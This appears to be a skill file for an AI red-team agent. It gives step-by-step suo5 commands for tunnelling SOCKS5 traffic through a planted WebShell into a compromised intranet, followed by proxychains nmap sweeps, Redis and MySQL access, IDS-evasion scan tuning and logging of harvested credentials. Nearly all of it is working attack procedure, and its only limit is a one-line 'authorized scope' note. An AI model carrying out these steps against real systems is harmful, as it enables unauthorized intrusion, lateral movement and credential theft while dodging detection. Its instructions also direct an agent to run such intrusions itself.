---
name: suo5-tunnel
description: Build a SOCKS5 tunnel through WebShell/HTTP with suo5 to proxy intranet traffic out (core intranet-breakthrough tool)
whenToUse: Once a machine is obtained (WebShell/RCE) and you need to enter the intranet for scanning and lateral movement
role: internal
enabled: true
---

# suo5 intranet tunnel

> **This is the only standard channel into an intranet**: after obtaining a WebShell/RCE you **must** first build a socks5 tunnel with suo5,
> register the tunnel in the database (`redteam_tunnel_add` kind=suo5) and verify it really works with `redteam_session_check`,
> and only then talk about intranet mapping and lateral movement. **Without a tunnel, do not hand-roll intranet probing scripts** — hand-rolling is both slow and likely to kill the entry point.
> The tunnel entry WebShell must be a Behinder/Godzilla shell (see skill `webshell-toolkit`), otherwise the user cannot reuse it.

Binary: `$DSH_HOME/redteam/toolkit/suo5/suo5-linux-amd64` (v2.2.0, static Go, no dependencies)

## Building the tunnel
```bash
SUO5=$DSH_HOME/redteam/toolkit/suo5/suo5-linux-amd64

# 1) Use the WebShell as the tunnel endpoint (HTTP type)
$SUO5 -t "https://target.example.com/upload/x.jsp" -l 127.0.0.1:1080 -m socks5

# 2) When authentication is needed
$SUO5 -t "https://target.example.com/upload/x.jsp" -l 127.0.0.1:1080 --auth user:pass

# 3) HTTP proxy only (some tools only support an http proxy)
$SUO5 -t "https://target.example.com/upload/x.jsp" -l 127.0.0.1:8081 -m http
```
Parameter quick reference: `-t` target shell URL, `-l` local listener, `-m socks5|http`, `--auth user:pass`, `-r` reconnect interval, `--debug` to inspect traffic.

## Intranet operations through the tunnel
```bash
# curl through socks5
curl -s --socks5 127.0.0.1:1080 http://10.0.0.5:8080/ -I

# nmap must use -sT (full connect) + proxychains, or --proxies directly (newer versions)
proxychains4 -q nmap -sT -Pn -p 22,80,445,3389,3306,6379,8080 10.0.0.0/24 -oN runs/internal-nmap.txt

# Databases / middleware
proxychains4 -q redis-cli -h 10.0.0.6 -p 6379 info
proxychains4 -q mysql -h 10.0.0.7 -u root -p --connect-timeout=5

# Browser/API testing through the tunnel
curl -s --socks5 127.0.0.1:1080 "http://10.0.0.8:8080/api/user/1" -H "Cookie: JSESSIONID=..."
```

## Intranet scanning tempo (to avoid alerts)
- First do a `/24` liveness probe (`nmap -sn` through the tunnel or ICMP), then scan common ports on the live hosts.
- Lower the rate to `-T2 --max-rate 50` to avoid triggering IDS.
- `redteam_asset_add` every newly discovered asset (it automatically creates C-segments by /24), and mark `provenance="active"`, `tool="suo5+nmap"`.

## Persistence
- **Register as soon as it is built (mandatory)**: `redteam_tunnel_add` (`kind=suo5`, `listen=127.0.0.1:1080`, `entry=<WebShell URL>`, `reach=<reachable segments>`, `command=<full startup command>`), with `webshell_id` pointing at the corresponding WebShell record; then actually test connectivity with `redteam_session_check` and confirm status=active before moving on.
- Write the tunnel itself with `redteam_chain_add` (stage=pivot, detail describing the tunnel endpoint and local port).
- Persist each intranet asset, each successful login and each credential separately (asset/access/credential).
- If the tunnel drops, mark it down with `redteam_tunnel_update`; do not leave a tunnel that "looks like it is running but is actually dead" for later roles to step into.

## Notes
- Clean up the tunnel endpoint file as needed after use, restoring the target to its original state.
- Free public proxies are not suitable for carrying a tunnel; suo5 goes through the target's own WebShell and needs no extra proxy.
- Use only within the authorized scope.
